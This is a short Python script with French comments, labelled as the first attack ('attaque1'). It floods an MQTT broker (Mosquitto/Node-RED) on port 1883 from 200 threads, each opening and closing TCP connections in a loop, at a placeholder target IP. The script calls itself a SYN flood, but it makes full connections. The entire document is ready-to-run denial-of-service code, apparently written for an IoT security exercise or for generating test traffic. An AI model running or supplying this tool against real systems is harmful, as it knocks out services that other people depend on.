import socket
import threading
import time

# ================= CONFIGURATION =================
TARGET_IP = "VOTRE_IP_BROKER"   # IP du PC Broker (Mosquitto / Node-RED)
TARGET_PORT = 1883           # Port MQTT
NB_THREADS = 200             # Nombre de threads paralleles
# =================================================

def syn_flood():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.1)
            s.connect((TARGET_IP, TARGET_PORT))
            s.close()
        except Exception:
            pass

if __name__ == "__main__":
    print("LANCEMENT DE L'ATTAQUE SYN FLOOD (attaque1)...")
    print(f"Cible : {TARGET_IP}:{TARGET_PORT}")
    print(f"Threads : {NB_THREADS}")
    print("Appuie sur Ctrl+C pour arreter.")

    threads = []
    for _ in range(NB_THREADS):
        t = threading.Thread(target=syn_flood, daemon=True)
        t.start()
        threads.append(t)

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\nAttaque arretee.")